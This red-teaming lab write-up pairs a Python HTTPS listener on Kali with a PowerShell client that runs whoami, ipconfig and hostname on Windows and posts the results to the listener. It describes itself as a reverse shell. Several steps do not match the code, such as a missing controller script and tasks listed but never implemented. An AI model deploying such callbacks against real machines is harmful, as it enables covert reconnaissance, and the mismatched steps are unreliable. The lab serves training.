# Red Teaming: Write A HTTPS Reverse-Shell As A Windows Executable

---

## Objectives

- Establish authenticated HTTPS communication between Kali Linux and Windows.
- Use TLS 1.2 or newer to protect communication.
- Collect Windows system information and diagnostic results.
- Allow Kali to queue predefined diagnostic tasks.
- Return task results from Windows to Kali.
- Upload synthetic test files from Windows to Kali.
- Download synthetic test files from Kali to Windows.
- Verify file integrity using SHA-256 hashes.
- Store diagnostic reports, task results, and audit logs.

---

## Tools and Technologies
- Kali Linux
- Windows 10
- Python 3
- PowerShell
- OpenSSL
- Bash
- cURL
- HTTPS / TLS 1.2+
- SHA-256
- JSON

---

## Lab Configuration

| Component | Configuration |
|---|---|
| Server OS | Kali Linux |
| Client OS | Windows 10 |
| Kali IP | 192.168.1.14 |
| Windows IP | 192.168.1.7 |
| HTTPS Port | 8443 |
| Protocol | HTTPS |
| TLS | 1.2 or newer |
| Authentication | Lab Token |

---
## Steps

### Step 1 — Create the Project Directory

On Kali Linux:

```bash
mkdir -p ~/HTTPS-Remote-Administration-Lab
cd ~/HTTPS-Remote-Administration-Lab
```

### Step 2 — Create Project Folders

```bash
mkdir -p server
mkdir -p client
mkdir -p certificates
mkdir -p test-files
mkdir -p received-files
mkdir -p evidence
mkdir -p logs
```

### Step 3 — Install Required Tools

```bash
sudo apt update
sudo apt install -y python3 openssl curl
```

### Step 4 — Generate the TLS Certificate

```bash
openssl req -x509 -newkey rsa:3072 -nodes \
-keyout certificates/server.key \
-out certificates/server.crt \
-sha256 -days 365 \
-subj "/CN=192.168.1.14" \
-addext "subjectAltName=IP:192.168.1.14"
```

Protect the private key:

```bash
chmod 600 certificates/server.key
```

### Step 5 — Prepare the Test Files

```bash
echo "HTTPS Remote Administration Lab" > test-files/kali-to-windows.txt
echo "SIMULATION ONLY - This is not the PsExec executable." > test-files/PsExec-SIMULATION.txt
```

### Step 6 — Configure the Lab Token

Generate a random token:

```bash
openssl rand -hex 32
```

Set the generated value as `LAB_TOKEN` in `server/server.py` and as `$LabToken` in `client/https-client.ps1`.

Both values must match.

### Step 7 — Create the Server

Save the server source code as:

server/server.py

```py
 import os
import json
import ssl
import hashlib
import threading
from datetime import datetime, timezone
from pathlib import Path
from urllib.parse import urlparse, parse_qs, unquote
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

ROOT = Path(__file__).resolve().parents[1]
CERT_DIR = ROOT / "certificates"
TEST_FILES = ROOT / "test-files"
RECEIVED_FILES = ROOT / "received-files"
EVIDENCE = ROOT / "evidence"

CERT_FILE = CERT_DIR / "server.crt"
KEY_FILE = CERT_DIR / "server.key"

HOST = "0.0.0.0"
PORT = 8443
MAX_FILE_SIZE = 10 * 1024 * 1024
TOKEN = os.environ.get("LAB_TOKEN")

for folder in (TEST_FILES, RECEIVED_FILES, EVIDENCE):
    folder.mkdir(parents=True, exist_ok=True)

if not TOKEN:
    raise SystemExit("ERROR: Set LAB_TOKEN before starting the server.")

if not CERT_FILE.exists() or not KEY_FILE.exists():
    raise SystemExit("ERROR: TLS certificate or key not found in certificates/.")

def safe_name(name):
    name = Path(unquote(name)).name
    if not name or name in (".", ".."):
        raise ValueError("Invalid filename")
    return name

class Handler(BaseHTTPRequestHandler):
    def send_bytes(self, status, data, content_type="application/json"):
        self.send_response(status)
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def send_json(self, status, obj):
        data = json.dumps(obj, indent=2).encode("utf-8")
        self.send_bytes(status, data)

    def authorized(self):
        supplied = self.headers.get("X-Lab-Token", "")
        return hashlib.sha256(supplied.encode()).digest() == hashlib.sha256(
            TOKEN.encode()
        ).digest()

    def do_GET(self):
        parsed = urlparse(self.path)
        params = parse_qs(parsed.query)

        if parsed.path == "/health":
            return self.send_json(200, {"status": "ok", "tls": "enabled"})

        if not self.authorized():
            return self.send_json(401, {"error": "Unauthorized"})

        if parsed.path == "/api/upload":
            try:
                name = safe_name(params.get("name", [""])[0])
            except ValueError:
                return self.send_json(400, {"error": "Invalid filename"})

            file_path = TEST_FILES / name
            if not file_path.is_file():
                return self.send_json(404, {"error": "Test file not found"})

            data = file_path.read_bytes()
            if len(data) > MAX_FILE_SIZE:
                return self.send_json(413, {"error": "File too large"})

            return self.send_bytes(
                200, data, "application/octet-stream"
            )

        return self.send_json(404, {"error": "Not found"})

    def do_POST(self):
        parsed = urlparse(self.path)
        params = parse_qs(parsed.query)

        if not self.authorized():
            return self.send_json(401, {"error": "Unauthorized"})

        try:
            length = int(self.headers.get("Content-Length", "0"))
        except ValueError:
            return self.send_json(400, {"error": "Invalid content length"})

        if length < 1 or length > MAX_FILE_SIZE:
            return self.send_json(413, {"error": "Invalid request size"})

        body = self.rfile.read(length)

        if parsed.path == "/api/report":
            try:
                report = json.loads(body.decode("utf-8"))
                if not isinstance(report, dict) or not isinstance(
                    report.get("diagnostics"), dict
                ):
                    raise ValueError("Invalid report structure")
            except (UnicodeDecodeError, json.JSONDecodeError, ValueError):
                return self.send_json(400, {"error": "Invalid report JSON"})

            report["received_at_utc"] = datetime.now(
                timezone.utc
            ).isoformat()

            stamp = datetime.now().strftime("%Y%m%d-%H%M%S")
            (EVIDENCE / f"windows-diagnostics-{stamp}.json").write_text(
                json.dumps(report, indent=2), encoding="utf-8"
            )
            (EVIDENCE / "windows-diagnostics-latest.json").write_text(
                json.dumps(report, indent=2), encoding="utf-8"
            )
            return self.send_json(200, {"status": "report received"})

        if parsed.path == "/api/download":
            try:
                name = safe_name(params.get("name", [""])[0])
            except ValueError:
                return self.send_json(400, {"error": "Invalid filename"})

            destination = RECEIVED_FILES / name
            destination.write_bytes(body)
            digest = hashlib.sha256(body).hexdigest()
            return self.send_json(
                200, {"status": "file received", "name": name, "sha256": digest}
            )

        return self.send_json(404, {"error": "Not found"})

    def log_message(self, fmt, *args):
        print("[HTTPS]", fmt % args)

def show_diagnostic(command):
    latest = EVIDENCE / "windows-diagnostics-latest.json"

    if not latest.exists():
        print("No Windows report received yet.")
        print("Run the HTTPS client on Windows first.")
        return

    try:
        report = json.loads(latest.read_text(encoding="utf-8"))
        item = report["diagnostics"][command]
    except (json.JSONDecodeError, KeyError, TypeError):
        print("The latest report is missing this diagnostic.")
        return

    print(f"\n--- Windows: {command} ---")
    print(f"Status: {item.get('status', 'unknown')}")
    output = item.get("stdout", "").rstrip()
    errors = item.get("stderr", "").rstrip()

    print(output if output else "(No output)")
    if errors:
        print("\nErrors:")
        print(errors)
    print("-------------------------\n")

def controller_console():
    print("\nController console")
    print("Commands: whoami | ipconfig | dir | hostname | show | help | quit")

    while True:
        try:
            command = input("controller> ").strip().lower()
        except (EOFError, KeyboardInterrupt):
            print()
            return

        if command == "help":
            print("whoami   - display saved Windows whoami output")
            print("ipconfig - display saved Windows ipconfig output")
            print("dir      - display saved Windows test-folder listing")
            print("hostname - display saved Windows hostname output")
            print("show     - display the complete latest report")
            print("quit     - exit the controller console")
        elif command in ("whoami", "ipconfig", "dir", "hostname"):
            show_diagnostic(command)
        elif command == "show":
            latest = EVIDENCE / "windows-diagnostics-latest.json"
            if latest.exists():
                print(latest.read_text(encoding="utf-8"))
            else:
                print("No Windows report received yet. Run the client first.")
        elif command == "quit":
            print("Controller console closed. Stop the server with CTRL+C.")
            return
        elif command:
            print("Unsupported command. Type help.")

def main():
    httpd = ThreadingHTTPServer((HOST, PORT), Handler)

    context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    context.minimum_version = ssl.TLSVersion.TLSv1_2
    context.load_cert_chain(str(CERT_FILE), str(KEY_FILE))
    httpd.socket = context.wrap_socket(httpd.socket, server_side=True)

    print(f"HTTPS server listening on {HOST}:{PORT}")
    print("TLS 1.2 or newer required.")
    print(f"Evidence directory: {EVIDENCE}")

    threading.Thread(target=controller_console, daemon=True).start()

    try:
        httpd.serve_forever()
    except KeyboardInterrupt:
        print("\nStopping HTTPS server...")
    finally:
        httpd.server_close()


if __name__ == "__main__":
    main()

```

### Step 8 — Create the Windows Client

Save the PowerShell client source code as:

client/https-client.ps1

```ps1
  $ErrorActionPreference = "Stop"

$Root = "C:\HTTPS-Remote-Administration-Lab"
$TestFiles = Join-Path $Root "test-files"
$ReceivedFiles = Join-Path $Root "received-files"
$Evidence = Join-Path $Root "evidence"

$Server = "https://192.168.1.14:8443"
$Token = $env:LAB_TOKEN

# Replace this with the SHA256 fingerprint of the Kali server certificate.
$ExpectedFingerprint = "F543C3F19D76380CF9BD1C30935D22D1DE0FA8D33CEE91365037CE8EEC9645CB"

foreach ($folder in @($TestFiles, $ReceivedFiles, $Evidence)) {
    New-Item -ItemType Directory -Force -Path $folder | Out-Null
}

if ([string]::IsNullOrWhiteSpace($Token)) {
    throw "LAB_TOKEN is not set in this PowerShell session."
}

if ($ExpectedFingerprint -like "REPLACE_*") {
    throw "Set ExpectedFingerprint before running the client."
}

$ExpectedFingerprint = $ExpectedFingerprint.Replace(":", "").Replace(" ", "").ToUpper()

[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

# Accept only the certificate whose SHA256 fingerprint matches the value above.
[Net.ServicePointManager]::ServerCertificateValidationCallback = {
    param($sender, $certificate, $chain, $sslPolicyErrors)

    $sha = [System.Security.Cryptography.SHA256]::Create()
    try {
        $hash = $sha.ComputeHash($certificate.GetRawCertData())
        $actual = ([BitConverter]::ToString($hash)).Replace("-", "").ToUpper()
        return ($actual -eq $ExpectedFingerprint)
    }
    finally {
        $sha.Dispose()
    }
}

$Headers = @{
    "X-Lab-Token" = $Token
}

function Invoke-LocalProgram {
    param(
        [string]$FilePath,
        [string]$Arguments = ""
    )

    $startInfo = New-Object System.Diagnostics.ProcessStartInfo
    $startInfo.FileName = $FilePath
    $startInfo.Arguments = $Arguments
    $startInfo.UseShellExecute = $false
    $startInfo.CreateNoWindow = $true
    $startInfo.RedirectStandardOutput = $true
    $startInfo.RedirectStandardError = $true

    $process = New-Object System.Diagnostics.Process
    $process.StartInfo = $startInfo

    [void]$process.Start()
    $stdout = $process.StandardOutput.ReadToEnd()
    $stderr = $process.StandardError.ReadToEnd()
    $process.WaitForExit()

    return @{
        status = $process.ExitCode
        stdout = $stdout
        stderr = $stderr
    }
}

Write-Host "Collecting fixed Windows diagnostics..."

$diagnostics = @{}

$diagnostics["whoami"] = Invoke-LocalProgram `
    -FilePath "$env:WINDIR\System32\whoami.exe"

$diagnostics["ipconfig"] = Invoke-LocalProgram `
    -FilePath "$env:WINDIR\System32\ipconfig.exe"

$diagnostics["hostname"] = Invoke-LocalProgram `
    -FilePath "$env:WINDIR\System32\hostname.exe"

# List only the lab's test-files directory; no arbitrary path is accepted.
try {
    $listing = Get-ChildItem -LiteralPath $TestFiles -Force |
        Select-Object Name, Length, LastWriteTime |
        Format-Table -AutoSize |
        Out-String

    $diagnostics["dir"] = @{
        status = 0
        stdout = $listing
        stderr = ""
    }
}
catch {
    $diagnostics["dir"] = @{
        status = 1
        stdout = ""
        stderr = $_.Exception.Message
    }
}

$report = @{
    computer_name = $env:COMPUTERNAME
    collected_at = (Get-Date).ToString("o")
    diagnostics = $diagnostics
}

$json = $report | ConvertTo-Json -Depth 8

$localReport = Join-Path $Evidence "windows-diagnostics-latest.json"
$json | Set-Content -LiteralPath $localReport -Encoding UTF8

Write-Host "Sending diagnostic report to Kali..."
Invoke-RestMethod `
    -Uri "$Server/api/report" `
    -Method Post `
    -Headers $Headers `
    -ContentType "application/json; charset=utf-8" `
    -Body ([System.Text.Encoding]::UTF8.GetBytes($json)) | Out-Host

# Download the predefined Kali test file, if it exists.
$downloadName = "kali-test.txt"
$downloadPath = Join-Path $ReceivedFiles $downloadName
$downloadUri = "$Server/api/upload?name=$downloadName"

try {
    Invoke-WebRequest `
        -Uri $downloadUri `
        -Headers $Headers `
        -OutFile $downloadPath `
        -UseBasicParsing

    Write-Host "Downloaded Kali test file: $downloadPath"
}
catch {
    Write-Host "Kali test file was not downloaded: $($_.Exception.Message)"
}

# Upload only the predefined Windows test file, if it exists.
$uploadName = "windows-test.txt"
$uploadPath = Join-Path $TestFiles $uploadName

if (Test-Path -LiteralPath $uploadPath -PathType Leaf) {
    $uploadUri = "$Server/api/download?name=$uploadName"

    Invoke-WebRequest `
        -Uri $uploadUri `
        -Method Post `
        -Headers $Headers `
        -InFile $uploadPath `
        -ContentType "application/octet-stream" `
        -UseBasicParsing | Out-Null

    Write-Host "Uploaded Windows test file: $uploadName"
}
else {
    Write-Host "No windows-test.txt found in $TestFiles; upload skipped."
}

Write-Host ""
Write-Host "Local diagnostic results:"
foreach ($name in @("whoami", "ipconfig", "dir", "hostname")) {
    Write-Host ""
    Write-Host "----- $name -----"
    Write-Host $diagnostics[$name].stdout
}

Write-Host ""
Write-Host "Client completed."```

Update its project root and server URL if your environment differs.

### Step 9 — Create the Controller Menu

Save the controller script as:

```text
controller/controller-menu.sh
```

### Step 9 — Validate the Server Code

```bash
python3 -m py_compile server/server.py
```

### Step 10 — Start the HTTPS Server

Open a Kali terminal:

```bash
cd ~/HTTPS-Remote-Administration-Lab
python3 server/server.py
```

The server listens on:

```text
https://192.168.1.14:8443
```

### Step 11 — Configure the Windows Client

Copy the project directory to:

```text
C:\HTTPS-Remote-Administration-Lab
```

Import the lab certificate into the current user's trusted root store, if appropriate for the isolated lab:

```powershell
Import-Certificate `
-FilePath C:\HTTPS-Remote-Administration-Lab\certificates\server.crt `
-CertStoreLocation Cert:\CurrentUser\Root
```

### Step 12 — Run the Windows Client

Open PowerShell:

```powershell
Set-Location C:\HTTPS-Remote-Administration-Lab
.\client\https-client.ps1
```

Keep the client running while selecting tasks from the Kali controller menu.

Available Diagnostic Tasks

The controller supports the following predefined task IDs:

| Task | Description |
|---|---|
| hostname | Retrieves the Windows computer name |
| whoami | Retrieves the current Windows identity |
| user_groups | Retrieves the current user's group information |
| os_version | Retrieves Windows version information |
| ipconfig | Retrieves network configuration |
| dir | Lists files in the lab test-files directory |
| network_adapters | Displays network adapter information |
| disk_summary | Displays local disk summary |
| session_demo | Displays a predefined session simulation message |

The controller queues task IDs only. It does not provide arbitrary command execution or an interactive shell.

---

## My Solution:

[View My Solution:](https://youtu.be/rut_tPmqlYo)

---
